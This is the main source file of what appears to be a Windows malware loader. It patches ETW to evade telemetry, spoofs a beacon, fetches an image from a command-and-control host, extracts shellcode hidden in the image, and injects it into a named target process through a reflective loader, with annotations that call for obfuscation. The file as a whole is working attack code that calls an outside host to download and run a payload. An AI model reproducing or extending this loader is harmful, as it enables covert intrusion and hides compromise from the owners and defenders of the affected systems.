#include "Utils/config.h"
#include "execute/Steganography.h"
#include "execute/injector.h"
#include "Utils/obfuscate.h"
#include "evasion/patching/etw_patching.h"
#include "evasion/spoof/spoof_beacon.h"

__attribute__((annotate("obf: vm(hardened=1,useAES=1,regEncrypt=1)")))

int main(){
    etwpatching();
    SpoofInit();

    ImageInfo image = GetImage(C2_HOST, C2_PORT);
    if(image.ImageBlob.empty()){
        return 1;
    }

    ImageInfo result = ExtractShellCode(image.ImageBlob);
    if(result.shellcode.empty()){
        return 1;
    }

    DWORD targetPid = GetPidByName(TARGET_PROCESS);
    if (targetPid == 0) {
        return 1;
    }

    DWORD exitCode = 0;

    HMODULE hMod = LoadLibraryR(result.shellcode, targetPid, &exitCode);
    if(!hMod){
        return 1;
    }

    return 0;
}
